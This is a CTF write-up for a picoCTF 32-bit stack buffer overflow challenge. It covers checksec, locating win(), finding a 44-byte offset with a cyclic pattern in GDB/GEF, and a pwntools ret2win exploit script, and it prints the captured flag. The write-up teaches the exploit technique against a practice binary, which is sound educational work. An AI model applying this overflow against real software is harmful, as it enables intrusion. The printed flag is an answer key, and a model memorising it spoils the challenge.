---
title: "Echo_escape_2: ret2win via buffer overflow"
description: "A classic picoCTF stack overflow: no canary, no PIE, so overwrite the return address and jump straight to win()."
date: 2026-12-09
category: writeup
tags: [pwn, buffer-overflow, ret2win, picoctf]
event: "picoCTF"
draft: false
---

A beginner-friendly binary exploitation challenge from picoCTF. We're given a 32-bit executable and its C source. The protections are weak enough that a plain stack buffer overflow is all we need to redirect execution into a `win()` function.

## Recon

First, check the binary's protections with pwntools:

```
┏[kensya]
┖[~/CTFS/picoCTF/Binary/Echo_escape_2]> pwn checksec vuln
[*] '/home/kensya/CTFS/picoCTF/Binary/Echo_escape_2/vuln'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

Two things stand out:

- **No canary:** nothing guards the return address, so we can overflow straight past it without tripping a stack check.
- **No PIE:** the binary loads at a fixed base (`0x8048000`), so function addresses are constant across runs. No leak needed.

NX is on, but we don't care: we're not injecting shellcode, just reusing a function that's already in the binary.

Feeding the program a long input confirms the bug: it crashes with a segmentation fault, which means we're overwriting something we shouldn't, almost certainly the saved return address.

## Finding the target

The binary isn't stripped, so the symbols are intact. There's a `win()` function we want to reach:

```
┏[kensya]
┖[~/CTFS/picoCTF/Binary/Echo_escape_2]> nm vuln | grep win
08049276 T win
```

So `win()` lives at `0x08049276`. That's our jump target.

## Finding the offset

Next we need the exact distance from the start of our input to the saved return address. A cyclic (De Bruijn) pattern makes this easy, since every 4-byte window is unique, so wherever it lands in `$eip` tells us the offset.

```
┏[kensya]
┖[~/CTFS/picoCTF/Binary/Echo_escape_2]> python3 -c "from pwn import *; print(cyclic(100).decode())"
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
```

Feed that pattern to the program under GDB (with GEF). It crashes, and the saved return address we control ends up in `$eip`:

```
$eip   : 0x6161616c ("laaa"?)
```

Let GEF work the offset back out of that value:

```
gef➤  pattern offset 0x6161616c
[+] Searching for '6c616161'/'6161616c' with period=4
[+] Found at offset 44 (little-endian search) likely
```

So the offset is **44 bytes**: 44 bytes of padding fill the buffer and everything up to the saved return address, and whatever comes next overwrites it.

## Building the exploit

The payload is simple: 44 bytes of filler, then the address of `win()` packed as a little-endian 32-bit value.

```python
from pwn import *

elf = context.binary = ELF("./vuln")
p = process(elf.path)

offset = 44
payload = b"A" * offset
payload += p32(elf.sym["win"])   # 0x08049276, little-endian

p.sendline(payload)
p.interactive()
```

Using `elf.sym["win"]` instead of hard-coding the address keeps the script readable and handles the little-endian packing for us.

## Flag

Running it returns the flag:

```
FLAG: picoCTF{fgets_0v3rfl0w42_5102a014}
```

The flag name is a nod to the root cause: an `fgets()` call with a size larger than the destination buffer, which is exactly the overflow we abused.

## Takeaways

- No canary + no PIE is the easiest possible ret2win setup: fixed addresses, no leak, no stack guard.
- A cyclic pattern plus `pattern offset` beats guessing the offset by hand every time.
- NX only stops you from *executing* data on the stack. Reusing existing code, like jumping to `win()`, sidesteps it entirely.
